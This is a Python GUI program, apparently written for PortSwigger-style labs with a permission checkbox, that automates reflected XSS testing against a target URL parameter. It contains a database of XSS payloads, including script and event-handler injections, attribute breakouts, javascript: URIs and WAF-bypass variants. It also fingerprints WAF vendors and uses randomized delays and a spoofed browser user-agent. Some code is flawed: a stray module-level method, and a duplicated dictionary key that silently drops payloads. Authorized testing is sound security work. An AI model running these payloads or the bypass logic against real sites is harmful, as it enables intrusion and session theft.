import tkinter as tk
from tkinter import scrolledtext, messagebox, ttk
import requests
import re
import time
import random
import json
import os
from threading import Thread
from urllib.parse import quote, urlencode
from datetime import datetime

# ============================================
# БАЗА ПРОВЕРЕННЫХ ПЕЙЛОАДОВ
# ============================================



def check_xss_success(self, resp, payload, context):
    body_lower = resp.text.lower()
    
    # Проверяем, что пейлоад НЕ закодирован
    if "\\u003c" in body_lower or "&lt;" in body_lower:
        return False, "encoded"
    
    # Проверяем контекст
    if "innertext" in body_lower or "textcontent" in body_lower:
        # innerText не выполняет HTML/JS
        # Успех только если пейлоад содержит ${} для template literal
        if "${" in payload and "alert" in body_lower:
            return True, "template_literal"
        return False, "innerText_sink"
    
    # Обычная проверка
    if "onerror=alert" in body_lower or "<script>alert" in body_lower:
        return True, "html_injection"
    
    return False, "not_found"





PAYLOADS_DB = {
    "javascript_string":[
        {"payload": "${alert(1)}", "technique": "template_literal_basic"},
        {"payload": "${alert(1)}//", "technique": "template_literal_with_comment"},
        {"payload": "${alert(1)}//`", "technique": "template_literal_close"},
        {"payload": "\\${alert(1)}", "technique": "escaped_template_literal"},
    ],
    "html_tag": [
        {"payload": "<script>alert(1)</script>", "technique": "classic_script"},
        {"payload": "<img src=x onerror=alert(1)>", "technique": "img_onerror"},
        {"payload": "<svg onload=alert(1)>", "technique": "svg_onload"},
        {"payload": "<details open ontoggle=alert(1)>", "technique": "details_ontoggle"},
        {"payload": "<marquee onstart=alert(1)>", "technique": "marquee_onstart"},
        {"payload": "<body onresize=alert(1)>", "technique": "body_onresize"},
        {"payload": "<video src=x onerror=alert(1)>", "technique": "video_onerror"},
        {"payload": "<audio src=x onerror=alert(1)>", "technique": "audio_onerror"},
        {"payload": "<iframe onload=alert(1)>", "technique": "iframe_onload"},
        {"payload": "<input autofocus onfocus=alert(1)>", "technique": "input_onfocus"},
        {"payload": "<math><mtext><table><mglyph><svg><mtext><style><path id=</style><img src=x onerror=alert(1)>", "technique": "polyglot_math"},
    ],
    "html_attribute": [
        {"payload": '" onfocus="alert(1)" x="', "technique": "quote_break_onfocus"},
        {"payload": '" onmouseover="alert(1)" x="', "technique": "quote_break_onmouseover"},
        {"payload": '" onclick="alert(1)" x="', "technique": "quote_break_onclick"},
        {"payload": '" autofocus onfocus="alert(1)" x="', "technique": "autofocus_break"},
        {"payload": '"><img src=x onerror=alert(1)>', "technique": "tag_break_img"},
        {"payload": '"><svg onload=alert(1)>', "technique": "tag_break_svg"},
        {"payload": '"><details open ontoggle=alert(1)>', "technique": "tag_break_details"},
        {"payload": '" onblur="alert(1)" x="', "technique": "onblur_break"},
    ],
    "javascript_string": [
        {"payload": "';alert(1);//", "technique": "single_quote_break"},
        {"payload": '";alert(1);//', "technique": "double_quote_break"},
        {"payload": "`;alert(1);//", "technique": "template_literal_break"},
        {"payload": "';alert(1);var x='", "technique": "quote_close_var"},
        {"payload": "1;alert(1);//", "technique": "semicolon_break"},
        {"payload": "1);alert(1);//", "technique": "paren_break"},
    ],
    "url_attribute": [
        {"payload": "javascript:alert(1)", "technique": "javascript_protocol"},
        {"payload": "data:text/html,<script>alert(1)</script>", "technique": "data_uri"},
        {"payload": "vbscript:alert(1)", "technique": "vbscript_protocol"},
    ],
    "waf_bypass": [
        {"payload": "<scr<script>ipt>alert(1)</scr</script>ipt>", "technique": "nested_tag_bypass"},
        {"payload": "<scr\\t\\ipt>alert(1)</scr\\t\\ipt>", "technique": "tab_bypass"},
        {"payload": "<scr\\x00ipt>alert(1)</scr\\x00ipt>", "technique": "null_byte_bypass"},
        {"payload": "%3Cscript%3Ealert(1)%3C/script%3E", "technique": "full_url_encoding"},
        {"payload": "<ScRiPt>alert(1)</ScRiPt>", "technique": "case_mixed"},
        {"payload": "<img src=x onerror=\"alert(1)\" />", "technique": "quoted_event"},
        {"payload": "<details open ontoggle=\"alert(1)\">", "technique": "quoted_details"},
        {"payload": "<svg><script>alert(1)</script></svg>", "technique": "svg_nested_script"},
    ],
}

# Сигнатуры WAF
WAF_SIGNATURES = {
    "Cloudflare": ["cloudflare", "cf-ray", "__cfduid", "cf-cache-status"],
    "Akamai": ["akamai", "akamaighost", "x-akamai-transformed"],
    "AWS WAF": ["x-amz-cf-id", "x-amzn-requestid", "x-amzn-waf"],
    "ModSecurity": ["mod_security", "modsecurity", "modsec"],
    "Nginx WAF": ["nginx", "x-nginx-cache", "naxsi"],
    "FortiWeb": ["fortiweb", "fortinet", "fortiwaf"],
    "Imperva": ["imperva", "incap_ses", "visid_incap"],
    "Sucuri": ["sucuri", "x-sucuri", "sucuricloud"],
    "Barracuda": ["barra_counter_session", "barra_login"],
    "Comodo WAF": ["comodo", "cwf"],
}

# ============================================
# МОНИТОР ОТВЕТОВ
# ============================================
class ResponseMonitor:
    def __init__(self):
        self.logs = []
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
            "Accept-Language": "ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7",
        })
    
    def detect_waf(self, resp):
        """Определяет WAF по сигнатурам"""
        headers_str = str(resp.headers).lower()
        body_lower = resp.text.lower()
        combined = headers_str + body_lower
        
        for waf_name, signatures in WAF_SIGNATURES.items():
            for sig in signatures:
                if sig in combined:
                    return waf_name
        return "unknown"
    
    def send_request(self, url, param_name, payload, method="GET", extra_data=None):
        """Отправляет запрос и возвращает лог"""
        time.sleep(random.uniform(1.5, 3.0))
        
        encoded_payload = quote(payload, safe='')
        
        try:
            if method == "GET":
                separator = "&" if "?" in url else "?"
                test_url = f"{url}{separator}{param_name}={encoded_payload}"
                start = time.time()
                resp = self.session.get(test_url, timeout=15, allow_redirects=True)
            else:
                data = extra_data or {}
                data[param_name] = payload
                start = time.time()
                resp = self.session.post(url, data=data, timeout=15, allow_redirects=True)
            
            elapsed_ms = int((time.time() - start) * 1000)
            body_lower = resp.text.lower()
            
            # Определяем WAF
            waf_name = self.detect_waf(resp)
            
            # Определяем блокировку
            blocked = False
            block_reason = ""
            
            if resp.status_code in (403, 429, 503, 406):
                blocked = True
                block_reason = f"HTTP {resp.status_code}"
            
            if waf_name != "unknown" and resp.status_code in (403, 406, 429):
                blocked = True
                block_reason = f"WAF {waf_name} blocked"
            
            # Проверяем признаки блокировки в теле
            block_indicators = [
                "forbidden", "blocked", "not allowed", "нежелательная",
                "access denied", "request rejected", "suspicious"
            ]
            for indicator in block_indicators:
                if indicator in body_lower and resp.status_code >= 400:
                    blocked = True
                    block_reason = f"Block indicator: {indicator}"
                    break
            
            # Проверяем успех XSS
            xss_success = False
            success_indicators = [
                "alert(1)", "alert('1')", 'alert("1")',
                "console.log", "document.cookie",
                "<script>alert", "onerror=alert",
                "onfocus=alert", "onload=alert",
            ]
            for indicator in success_indicators:
                if indicator in body_lower:
                    xss_success = True
                    break
            
            # Проверяем экранирование
            escaped = False
            if quote(payload, safe='')[0:10] in resp.text:
                escaped = True
            
            log = {
                "timestamp": datetime.now().strftime("%H:%M:%S"),
                "payload": payload,
                "technique": "unknown",
                "status_code": resp.status_code,
                "response_time_ms": elapsed_ms,
                "waf": waf_name,
                "blocked": blocked,
                "block_reason": block_reason,
                "xss_success": xss_success,
                "escaped": escaped,
                "response_length": len(resp.text),
            }
            
            self.logs.append(log)
            return log
            
        except requests.exceptions.Timeout:
            return self._log_error(payload, "Timeout", start if 'start' in locals() else time.time())
        except requests.exceptions.ConnectionError:
            return self._log_error(payload, "Connection error", start if 'start' in locals() else time.time())
        except Exception as e:
            return self._log_error(payload, str(e), start if 'start' in locals() else time.time())
    
    def _log_error(self, payload, error, start_time):
        log = {
            "timestamp": datetime.now().strftime("%H:%M:%S"),
            "payload": payload,
            "technique": "unknown",
            "status_code": 0,
            "response_time_ms": int((time.time() - start_time) * 1000),
            "waf": "error",
            "blocked": True,
            "block_reason": error,
            "xss_success": False,
            "escaped": False,
            "response_length": 0,
        }
        self.logs.append(log)
        return log
    
    def export_results(self, filename="xss_results.json"):
        """Экспорт результатов в JSON"""
        with open(filename, "w", encoding="utf-8") as f:
            json.dump(self.logs, f, indent=2, ensure_ascii=False)
        return filename


# ============================================
# АНАЛИЗАТОР КОНТЕКСТА
# ============================================
class ContextAnalyzer:
    @staticmethod
    def analyze(html_snippet):
        """Определяет контекст по HTML-фрагменту"""
        html_lower = html_snippet.lower().strip()
        
        # Проверяем JavaScript-контекст
        if re.search(r'var\s+\w+\s*=\s*[\'"]', html_lower):
            return "javascript_string", "JavaScript переменная"
        if re.search(r'=\s*[\'"][^\'"]*\$\{', html_lower):
            return "javascript_string", "Template literal"
        
        # Проверяем URL-атрибуты
        if re.search(r'href\s*=\s*[\'"]', html_lower):
            return "url_attribute", "Атрибут href"
        if re.search(r'src\s*=\s*[\'"]', html_lower):
            return "url_attribute", "Атрибут src"
        if re.search(r'action\s*=\s*[\'"]', html_lower):
            return "url_attribute", "Атрибут action"
        
        # Проверяем HTML-атрибуты
        if re.search(r'<input[^>]*value\s*=\s*[\'"]', html_lower):
            return "html_attribute", "Атрибут value в input"
        if re.search(r'<[a-z]+\s+[^>]*\w+\s*=\s*[\'"]', html_lower):
            return "html_attribute", "HTML атрибут в кавычках"
        
        # Проверяем строгие контейнеры
        if re.search(r'<select[^>]*>', html_lower):
            return "html_tag_strict", "Строгий контейнер <select>"
        if re.search(r'<table[^>]*>', html_lower):
            return "html_tag_strict", "Строгий контейнер <table>"
        
        # Проверяем текстовые теги
        if re.search(r'<(p|div|h[1-6]|span|li|td|th)[^>]*>', html_lower):
            return "html_tag", "Текстовый HTML-тег"
        
        # По умолчанию
        return "html_tag", "Неизвестный HTML-контекст"


# ============================================
# ГЛАВНЫЙ GUI
# ============================================
class XSSScanner:
    def __init__(self, root):
        self.root = root
        self.root.title("XSS Scanner v2.0")
        self.root.geometry("1100x900")
        self.root.configure(bg="#1e1e1e")
        
        self.monitor = ResponseMonitor()
        self.analyzer = ContextAnalyzer()
        self.testing = False
        
        self.setup_gui()
    
    def setup_gui(self):
        style = ttk.Style()
        style.theme_use("clam")
        
        # Заголовок
        title_frame = tk.Frame(self.root, bg="#1e1e1e")
        title_frame.pack(fill="x", pady=10)
        tk.Label(title_frame, text="🔍 XSS Scanner v2.0", 
                font=("Arial", 18, "bold"), bg="#1e1e1e", fg="#00ff00").pack()
        
        # Проверка на разрешение
        perm_frame = tk.Frame(self.root, bg="#2d2d2d", padx=10, pady=5)
        perm_frame.pack(fill="x", padx=10)
        self.permission_var = tk.BooleanVar()
        tk.Checkbutton(perm_frame, text="✅ У меня есть разрешение на тестирование этого сайта (bug bounty / свой сайт)",
                      variable=self.permission_var, bg="#2d2d2d", fg="#ffffff",
                      selectcolor="#1e1e1e").pack(side="left")
        
        # URL и параметр
        url_frame = tk.Frame(self.root, bg="#2d2d2d", padx=10, pady=5)
        url_frame.pack(fill="x", padx=10)
        tk.Label(url_frame, text="URL:", bg="#2d2d2d", fg="#ffffff", width=8, anchor="w").pack(side="left")
        self.url_entry = tk.Entry(url_frame, width=60, bg="#1e1e1e", fg="#00ff00", insertbackground="#00ff00")
        self.url_entry.pack(side="left", padx=5)
        self.url_entry.insert(0, "https://lab-id.web-security-academy.net/")
        
        tk.Label(url_frame, text="Параметр:", bg="#2d2d2d", fg="#ffffff").pack(side="left", padx=(10, 0))
        self.param_entry = tk.Entry(url_frame, width=15, bg="#1e1e1e", fg="#00ff00", insertbackground="#00ff00")
        self.param_entry.pack(side="left", padx=5)
        self.param_entry.insert(0, "search")
        
        # Метод запроса
        tk.Label(url_frame, text="Метод:", bg="#2d2d2d", fg="#ffffff").pack(side="left", padx=(10, 0))
        self.method_var = tk.StringVar(value="GET")
        method_menu = ttk.Combobox(url_frame, textvariable=self.method_var, values=["GET", "POST"], width=5, state="readonly")
        method_menu.pack(side="left", padx=5)
        
        # HTML контекст
        ctx_frame = tk.Frame(self.root, bg="#2d2d2d", padx=10, pady=5)
        ctx_frame.pack(fill="x", padx=10)
        tk.Label(ctx_frame, text="HTML контекст (куда попадает ввод):", 
                bg="#2d2d2d", fg="#ffffff", anchor="w").pack(fill="x")
        self.context_entry = scrolledtext.ScrolledText(ctx_frame, height=3, bg="#1e1e1e", fg="#00ff00", insertbackground="#00ff00")
        self.context_entry.pack(fill="x", pady=5)
        self.context_entry.insert("1.0", '<input type="text" value="test123">')
        
        # Кнопка анализа контекста
        tk.Button(ctx_frame, text="🔍 Анализировать контекст", command=self.analyze_context,
                 bg="#4a4a4a", fg="#ffffff", activebackground="#5a5a5a").pack(side="right")
        
        # Результат анализа
        self.context_result_var = tk.StringVar(value="Контекст не определён")
        tk.Label(ctx_frame, textvariable=self.context_result_var, 
                bg="#2d2d2d", fg="#ffff00").pack(fill="x")
        
        # Выбор категории пейлоадов
        cat_frame = tk.Frame(self.root, bg="#2d2d2d", padx=10, pady=5)
        cat_frame.pack(fill="x", padx=10)
        tk.Label(cat_frame, text="Категория пейлоадов:", bg="#2d2d2d", fg="#ffffff").pack(side="left")
        self.category_var = tk.StringVar(value="html_tag")
        categories = list(PAYLOADS_DB.keys())
        cat_menu = ttk.Combobox(cat_frame, textvariable=self.category_var, values=categories, state="readonly")
        cat_menu.pack(side="left", padx=5)
        
        # Задержка между запросами
        tk.Label(cat_frame, text="Задержка (сек):", bg="#2d2d2d", fg="#ffffff").pack(side="left", padx=(20, 0))
        self.delay_var = tk.StringVar(value="2-4")
        tk.Entry(cat_frame, textvariable=self.delay_var, width=8, bg="#1e1e1e", fg="#868686").pack(side="left", padx=5)
        
        # Кнопки управления
        btn_frame = tk.Frame(self.root, bg="#1e1e1e", padx=10, pady=10)
        btn_frame.pack(fill="x")
        
        self.start_btn = tk.Button(btn_frame, text="▶ Запустить сканирование", command=self.start_scanning,
                                   bg="#00aa00", fg="#ffffff", font=("Arial", 11, "bold"),
                                   activebackground="#00cc00", width=25)
        self.start_btn.pack(side="left", padx=5)
        
        self.stop_btn = tk.Button(btn_frame, text="⏹ Стоп", command=self.stop_scanning,
                                  bg="#aa0000", fg="#ffffff", font=("Arial", 11, "bold"),
                                  activebackground="#cc0000", width=10, state="disabled")
        self.stop_btn.pack(side="left", padx=5)
        
        tk.Button(btn_frame, text="💾 Экспорт JSON", command=self.export_results,
                 bg="#4a4a4a", fg="#ffffff", activebackground="#5a5a5a").pack(side="left", padx=5)
        
        tk.Button(btn_frame, text="🗑 Очистить", command=self.clear_all,
                 bg="#4a4a4a", fg="#ffffff", activebackground="#5a5a5a").pack(side="right", padx=5)
        
        # Статус
        self.status_var = tk.StringVar(value="Готов к работе")
        tk.Label(self.root, textvariable=self.status_var, bg="#1e1e1e", fg="#00ff00",
                font=("Arial", 10)).pack(fill="x", padx=10)
        
        # Результаты
        tk.Label(self.root, text="📊 Результаты сканирования:", bg="#1e1e1e", fg="#ffffff",
                font=("Arial", 12, "bold"), anchor="w").pack(fill="x", padx=10, pady=(10, 0))
        
        self.result_text = scrolledtext.ScrolledText(self.root, height=30, 
                                                      bg="#0d0d0d", fg="#00ff00",
                                                      font=("Consolas", 10),
                                                      insertbackground="#00ff00")
        self.result_text.pack(fill="both", expand=True, padx=10, pady=10)
        
        # Статистика
        self.stats_var = tk.StringVar(value="Протестировано: 0 | Успешных: 0 | Заблокировано: 0")
        tk.Label(self.root, textvariable=self.stats_var, bg="#1e1e1e", fg="#ffff00",
                font=("Arial", 10)).pack(fill="x", padx=10, pady=(0, 10))
    
    def analyze_context(self):
        """Анализирует HTML-контекст"""
        html = self.context_entry.get("1.0", "end-1c").strip()
        if not html:
            messagebox.showwarning("Внимание", "Введите HTML-контекст")
            return
        
        context_type, description = self.analyzer.analyze(html)
        self.context_result_var.set(f"✅ {description} → категория: {context_type}")
        self.category_var.set(context_type)
        
        self.log_to_result(f"🔍 Анализ контекста: {description}", "info")
        self.log_to_result(f"   Рекомендуемая категория: {context_type}", "info")
        self.log_to_result(f"   Доступно пейлоадов: {len(PAYLOADS_DB.get(context_type, []))}", "info")
    
    def log_to_result(self, text, level="info"):
        """Логирует текст в окно результатов с цветом"""
        colors = {
            "info": "#00ff00",
            "success": "#00ffff",
            "error": "#ff4444",
            "warning": "#ffff00",
            "blocked": "#ff8800",
        }
        self.result_text.insert("end", text + "\n", level)
        self.result_text.tag_config(level, foreground=colors.get(level, "#00ff00"))
        self.result_text.see("end")
        self.root.update_idletasks()
    
    def update_stats(self):
        """Обновляет статистику"""
        total = len(self.monitor.logs)
        success = sum(1 for log in self.monitor.logs if log["xss_success"])
        blocked = sum(1 for log in self.monitor.logs if log["blocked"])
        self.stats_var.set(f"Протестировано: {total} | ✅ Успешных: {success} | 🔴 Заблокировано: {blocked}")
    
    def start_scanning(self):
        """Запускает сканирование"""
        if not self.permission_var.get():
            messagebox.showerror("Ошибка", "⚠️ Подтвердите разрешение на тестирование!")
            return
        
        url = self.url_entry.get().strip()
        param = self.param_entry.get().strip()
        
        if not url or not param:
            messagebox.showerror("Ошибка", "Введите URL и параметр")
            return
        
        if not url.startswith("http"):
            messagebox.showerror("Ошибка", "URL должен начинаться с http:// или https://")
            return
        
        category = self.category_var.get()
        payloads = PAYLOADS_DB.get(category, [])
        
        if not payloads:
            messagebox.showerror("Ошибка", f"Нет пейлоадов для категории {category}")
            return
        
        self.testing = True
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        self.monitor.logs = []
        
        self.result_text.delete("1.0", "end")
        self.log_to_result(f"🚀 Запуск сканирования", "info")
        self.log_to_result(f"   URL: {url}", "info")
        self.log_to_result(f"   Параметр: {param}", "info")
        self.log_to_result(f"   Категория: {category} ({len(payloads)} пейлоадов)", "info")
        self.log_to_result("=" * 60, "info")
        
        Thread(target=self.run_scanning, args=(url, param, payloads), daemon=True).start()
    
    def stop_scanning(self):
        """Останавливает сканирование"""
        self.testing = False
        self.log_to_result("\n⏹ Сканирование остановлено пользователем", "warning")
    
    def run_scanning(self, url, param, payloads):
        """Основной цикл сканирования"""
        success_found = False
        
        for i, payload_data in enumerate(payloads):
            if not self.testing:
                break
            
            payload = payload_data["payload"]
            technique = payload_data["technique"]
            
            self.status_var.set(f"Тестирую [{i+1}/{len(payloads)}]: {payload[:40]}...")
            self.log_to_result(f"\n[{i+1}] {payload}", "info")
            
            log = self.monitor.send_request(url, param, payload)
            log["technique"] = technique
            
            if log["blocked"]:
                self.log_to_result(f"   🔴 Заблокировано: {log['block_reason']}", "blocked")
            elif log["xss_success"]:
                self.log_to_result(f"   ✅ УСПЕХ! Техника: {technique}", "success")
                success_found = True
            elif log["escaped"]:
                self.log_to_result(f"   ⚠️ Экранировано (защита работает)", "warning")
            else:
                self.log_to_result(f"   🟢 Статус: {log['status_code']}, время: {log['response_time_ms']}мс", "info")
            
            self.update_stats()
            self.root.update_idletasks()
            
            # Останавливаем при первом успехе
            if success_found:
                self.log_to_result("\n" + "=" * 60, "success")
                self.log_to_result(f"🎉 НАЙДЕН РАБОЧИЙ ПЕЙЛОАД!", "success")
                self.log_to_result(f"   Пейлоад: {payload}", "success")
                self.log_to_result(f"   Техника: {technique}", "success")
                self.log_to_result("=" * 60, "success")
             
        
        self.testing = False
        self.start_btn.config(state="normal")
        self.stop_btn.config(state="disabled")
        
        if not success_found:
            self.log_to_result("\n" + "=" * 60, "warning")
            self.log_to_result("❌ Ни один пейлоад не сработал", "warning")
            self.log_to_result("Попробуйте другую категорию или проверьте WAF", "warning")
            self.log_to_result("=" * 60, "warning")
        
        self.status_var.set("Сканирование завершено")
    
    def export_results(self):
        """Экспортирует результаты"""
        if not self.monitor.logs:
            messagebox.showinfo("Информация", "Нет результатов для экспорта")
            return
        
        filename = self.monitor.export_results()
        messagebox.showinfo("Экспорт", f"Результаты сохранены в {filename}")
        self.log_to_result(f"\n💾 Результаты экспортированы в {filename}", "info")
    
    def clear_all(self):
        """Очищает все поля"""
        self.context_entry.delete("1.0", "end")
        self.result_text.delete("1.0", "end")
        self.monitor.logs = []
        self.context_result_var.set("Контекст не определён")
        self.status_var.set("Готов к работе")
        self.update_stats()


if __name__ == "__main__":
    root = tk.Tk()
    app = XSSScanner(root)
    root.mainloop()